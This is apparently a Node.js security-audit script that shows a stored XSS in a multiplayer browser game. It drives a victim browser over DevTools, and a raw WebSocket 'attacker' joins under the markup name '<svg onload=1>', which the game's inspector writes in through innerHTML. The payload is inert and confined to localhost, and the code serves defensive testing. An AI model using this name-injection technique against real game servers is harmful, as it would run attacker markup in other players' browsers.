// AUDIT — end-to-end demo of the name->inspector innerHTML XSS sink.
// Victim joins in the headless browser tab; a raw ws "attacker" joins with the
// name `<svg onload=1>` (13 chars, fits the 16-char server cap), sails away, and
// the victim right-clicks it -> main.js inspect() injects the name via innerHTML.
// We observe with a MutationObserver on #insp that live DOM nodes are created
// from the remote name. cwd=game.
import WebSocket from 'ws';
import fs from 'node:fs';
import path from 'node:path';

const CDP = 'http://127.0.0.1:9333';
const URL = 'http://localhost:8917/';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const out = {};
const VICTIM = process.env.TD_VICTIM || 'VICTIMX9';
const ATTACKER = process.env.TD_ATTACKER || '<svg onload=1>';

async function getPageTarget() {
  for (let i = 0; i < 30; i++) {
    try {
      const list = await (await fetch(`${CDP}/json`)).json();
      const page = list.find((t) => t.type === 'page');
      if (page) return page;
    } catch (_) {}
    await sleep(1000);
  }
  throw new Error('no page target');
}
const target = await getPageTarget();
const ws = new WebSocket(target.webSocketDebuggerUrl);
await new Promise((r, j) => { ws.on('open', r); ws.on('error', j); setTimeout(() => j(new Error('ws timeout')), 10000); });
let msgId = 0; const pending = new Map();
ws.on('message', (raw) => {
  const m = JSON.parse(raw.toString());
  if (m.id && pending.has(m.id)) { pending.get(m.id)(m); pending.delete(m.id); }
});
function send(method, params = {}) {
  return new Promise((resolve, reject) => {
    const id = ++msgId; pending.set(id, resolve);
    ws.send(JSON.stringify({ id, method, params }));
    setTimeout(() => { if (pending.has(id)) { pending.delete(id); reject(new Error('timeout ' + method)); } }, 60000);
  });
}
async function evalJs(expression) {
  const r = await send('Runtime.evaluate', { expression, returnByValue: true, awaitPromise: true });
  if (r.result?.exceptionDetails) return { error: r.result.exceptionDetails.exception?.description || r.result.exceptionDetails.text };
  return { value: r.result?.result?.value };
}

// ---------- victim joins in browser ----------
await send('Page.enable'); await send('Runtime.enable');
await send('Page.navigate', { url: 'about:blank' }); await sleep(300);
await send('Page.navigate', { url: URL });
for (let i = 0; i < 80; i++) {
  const b = (await evalJs(`({cards:document.querySelectorAll('.fcard').length})`)).value;
  if (b && b.cards >= 3) break;
  await sleep(250);
}
out.victimJoin = (await evalJs(`(async () => {
  document.querySelectorAll('.fcard')[0].click();
  const ni = document.getElementById('nameIn'); ni.value = ${JSON.stringify(VICTIM)}; ni.dispatchEvent(new Event('input'));
  document.getElementById('start').click();
  for (let i = 0; i < 120; i++) { const hn = document.getElementById('hName').textContent; if (hn && hn !== '—') return { hName: hn }; await new Promise(r => setTimeout(r, 250)); }
  return { error: 'no init' };
})()`)).value;
// MutationObserver on the inspector element
out.observerInstalled = (await evalJs(`(() => {
  // audit instrumentation: recorder global so a name payload can prove handler execution
  globalThis.__tdXssFired = 0;
  globalThis.x = () => { globalThis.__tdXssFired++; };
  globalThis.__tdMut = [];
  new MutationObserver((muts) => { for (const m of muts) for (const n of m.addedNodes) globalThis.__tdMut.push(n.nodeName + (n.getAttribute ? ':' + (n.getAttribute('onload') || '') : '')); }).observe(document.getElementById('insp'), { childList: true, subtree: true });
  return true;
})()`)).value;
await sleep(3000);

// ---------- attacker joins over raw ws and sails away ----------
const aws = new WebSocket('ws://localhost:8917/ws');
await new Promise((r, j) => { aws.on('open', r); aws.on('error', j); setTimeout(() => j(new Error('attacker ws timeout')), 8000); });
let attackerPos = null, attackerInit = null;
aws.on('message', (raw) => {
  const m = JSON.parse(raw.toString());
  if (m.t === 'init') attackerInit = { id: m.id, name: m.name, hasTk: !!m.tk };
  if (m.t === 'snap') attackerPos = { px: m.px, pz: m.pz };
});
aws.send(JSON.stringify({ t: 'join', name: ATTACKER, faction: 0, token: '' }));
await sleep(1500);
out.attackerInit = attackerInit; // server accepted the raw markup name as-is?
// sail ~150 m away so victim's inspect picks the attacker, not self
aws.send(JSON.stringify({ t: 'input', th: 1, ru: 0.35 }));
await sleep(9000);
aws.send(JSON.stringify({ t: 'input', th: 0, ru: 0 }));
await sleep(1500);
out.attackerPos = attackerPos;

// ---------- victim projects attacker to screen and right-clicks ----------
out.screen = (await evalJs(`((ax, az) => {
  try {
    const eng = BABYLON.Engine.LastCreatedEngine, scene = eng.scenes[0], cam = scene.activeCamera;
    const vp = cam.viewport.toGlobal(eng.getRenderWidth(), eng.getRenderHeight());
    const p = BABYLON.Vector3.Project(new BABYLON.Vector3(ax, 2, az), BABYLON.Matrix.Identity(), scene.getTransformMatrix(), vp);
    return { x: Math.round(p.x), y: Math.round(p.y), inView: p.x > 0 && p.y > 0 && p.x < innerWidth && p.y < innerHeight, iw: innerWidth, ih: innerHeight };
  } catch (e) { return { error: String(e) }; }
})(${attackerPos ? JSON.stringify(attackerPos.px) : 0}, ${attackerPos ? JSON.stringify(attackerPos.pz) : 0})`)).value;
if (out.screen && out.screen.inView) {
  await send('Input.dispatchMouseEvent', { type: 'mousePressed', x: out.screen.x, y: out.screen.y, button: 'right', clickCount: 1 });
  await send('Input.dispatchMouseEvent', { type: 'mouseReleased', x: out.screen.x, y: out.screen.y, button: 'right', clickCount: 1 });
  await sleep(1200);
}
out.inspector = (await evalJs(`({ html: document.getElementById('insp').innerHTML, display: getComputedStyle(document.getElementById('insp')).display, mutations: globalThis.__tdMut, xssFired: globalThis.__tdXssFired })`)).value;
aws.close();
console.log('--- RESULT ---'); console.log(JSON.stringify(out, null, 1));
process.exit(0);